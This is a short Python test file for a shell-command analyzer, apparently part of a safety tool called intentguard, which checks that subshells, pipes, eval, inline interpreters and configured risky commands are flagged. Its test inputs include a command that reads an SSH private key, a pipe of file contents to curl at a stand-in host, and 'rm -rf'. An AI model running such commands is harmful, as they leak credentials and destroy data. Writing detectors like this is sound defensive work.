from intentguard.engine.shell_ast import analyze_shell


def test_normal_command_is_not_flagged() -> None:
    result = analyze_shell("git status --short", {"rm"})
    quoted_command_name = analyze_shell("echo rm", {"rm"})

    assert not result.risky
    assert result.parse_error is None
    assert not quoted_command_name.risky_commands


def test_subshell_pipe_and_inline_interpreter_are_detected() -> None:
    subshell = analyze_shell("echo $(cat ~/.ssh/id_rsa)")
    pipeline = analyze_shell("cat file | curl https://example.invalid")
    interpreter = analyze_shell("python -c 'print(1)'")

    assert subshell.has_subshell
    assert pipeline.has_pipe
    assert interpreter.interpreter_flags == ("python -c",)


def test_redirect_eval_and_configured_risky_command_are_detected() -> None:
    assert analyze_shell("echo secret >> output.txt").has_redirect
    assert analyze_shell("eval payload").has_eval
    assert analyze_shell("rm -rf build", {"rm"}).risky_commands == ("rm",)
